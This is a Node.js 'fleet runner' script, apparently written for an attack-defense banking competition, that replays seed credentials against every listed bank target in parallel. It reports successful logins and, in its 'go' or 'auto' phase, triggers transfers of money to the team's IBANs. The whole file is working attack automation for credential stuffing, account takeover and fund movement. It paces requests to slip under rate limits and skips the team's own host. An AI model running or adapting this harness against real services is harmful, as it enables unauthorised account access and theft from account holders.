#!/usr/bin/env node
// Fleet runner: replay our seed credentials against every target of the official arena list.
//
//   node run-targets.mjs --file targets.txt --phase dry      # login + balances only, no money
//   node run-targets.mjs --file targets.txt --phase auto     # dry-run, then --go on the hits
//   node run-targets.mjs --file targets.txt --phase go       # money moves on every target
//
// Each target runs creds-replay.js, which paces itself at 3 requests/min and stops on 429/403.
// Different banks run in parallel (the rule is per bank). Money can only land on our team IBANs.
// Targets file: one "https://host  # label" per line, as published on Geran's GitHub.
import fs from 'node:fs';
import path from 'node:path';
import { spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { assertArenaTarget } from '../web/bankclient.js';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const REPO = path.resolve(HERE, '..', '..');
const CREDS = path.join(REPO, 'attack-tools', 'web', 'creds-replay.js');
const OUR_HOSTS = /178[.-]32[.-]85[.-]125/;
const arg = (name, dflt) => {
  const i = process.argv.indexOf('--' + name);
  if (i < 0) return dflt;
  const v = process.argv[i + 1];
  return v && !v.startsWith('--') ? v : true;
};
const FILE = String(arg('file', path.join(REPO, 'attack-tools', 'web', 'targets.txt')));
const PHASE = String(arg('phase', arg('go', false) ? 'go' : 'dry'));
const JOBS = Math.max(1, Math.min(8, Number(arg('jobs', 4))));
const ONLY = arg('only', null);
const RUNS = path.join(REPO, '..', 'reports', 'attack-runs');
fs.mkdirSync(RUNS, { recursive: true });
const TS = new Date().toISOString().replace(/[:.]/g, '-').slice(0, 19);

function targets() {
  if (!fs.existsSync(FILE)) { console.error(`no targets file at ${FILE}`); process.exit(2); }
  const out = [];
  for (const raw of fs.readFileSync(FILE, 'utf8').split('\n')) {
    const line = raw.trim();
    if (!line || line.startsWith('#')) continue;
    const url = line.split('#')[0].trim();
    if (!/^https?:\/\//i.test(url) || /PASTE-URL/i.test(url)) continue;
    const label = (line.split('#')[1] || '').trim() || new URL(url).hostname;
    if (ONLY && !label.toLowerCase().includes(String(ONLY).toLowerCase())) continue;
    let origin;
    try { origin = assertArenaTarget(url); } catch (e) { console.error(`skip ${label}: ${e.message}`); continue; }
    if (OUR_HOSTS.test(origin)) { console.error(`skip ${label}: our own bank`); continue; }
    out.push({ label, origin });
  }
  return out;
}

function runOne(t, go) {
  return new Promise((resolve) => {
    const slug = t.label.replace(/[^A-Za-z0-9._-]+/g, '_').slice(0, 40);
    const logPath = path.join(RUNS, `${slug}-${TS}-${go ? 'go' : 'dry'}.log`);
    const out = fs.createWriteStream(logPath);
    const child = spawn(process.execPath, [CREDS, t.origin, ...(go ? ['--go'] : [])], {
      cwd: REPO, env: { ...process.env, SECRETS_DIR: path.join(REPO, 'secrets') },
    });
    let text = '';
    child.stdout.on('data', (d) => { text += d; out.write(d); });
    child.stderr.on('data', (d) => { text += d; out.write(d); });
    child.on('close', (code) => {
      out.end();
      const hits = (text.match(/✓/g) || []).length;
      const sent = /SENT/.test(text);
      console.log(`${hits ? '✓' : '·'} ${t.label.padEnd(22)} ${go ? 'go' : 'dry'} exit=${code} logins=${hits} ${sent ? 'SENT' : ''} -> ${path.basename(logPath)}`);
      resolve({ label: t.label, origin: t.origin, phase: go ? 'go' : 'dry', code, hits, sent, log: logPath });
    });
  });
}

async function pool(items, n, fn) {
  const results = [];
  let i = 0;
  const workers = Array.from({ length: Math.min(n, items.length) }, async () => {
    while (i < items.length) {
      const k = i++;
      results[k] = await fn(items[k]);
    }
  });
  await Promise.all(workers);
  return results;
}

const list = targets();
if (!list.length) { console.error(`no usable target in ${FILE}`); process.exit(2); }
console.log(`fleet: ${list.length} target(s), phase=${PHASE}, jobs=${JOBS}\n${list.map((t) => `  - ${t.label} ${t.origin}`).join('\n')}\n`);

let results = [];
if (PHASE === 'dry' || PHASE === 'auto') results = await pool(list, JOBS, (t) => runOne(t, false));
if (PHASE === 'go') results = await pool(list, JOBS, (t) => runOne(t, true));
if (PHASE === 'auto') {
  const hits = results.filter((r) => r.hits > 0);
  console.log(`\nauto: ${hits.length}/${results.length} targets accepted at least one seed login; moving money on those.`);
  const goResults = await pool(hits, JOBS, (r) => runOne(r, true));
  results = results.concat(goResults);
}
const summary = { ts: TS, file: FILE, phase: PHASE, jobs: JOBS, results };
fs.writeFileSync(path.join(RUNS, `summary-${TS}.json`), JSON.stringify(summary, null, 1));
console.log(`\nsummary: ${path.join(RUNS, `summary-${TS}.json`)}`);
console.log('Verify every claimed move at the portal: money counts only once it is on a team IBAN.');
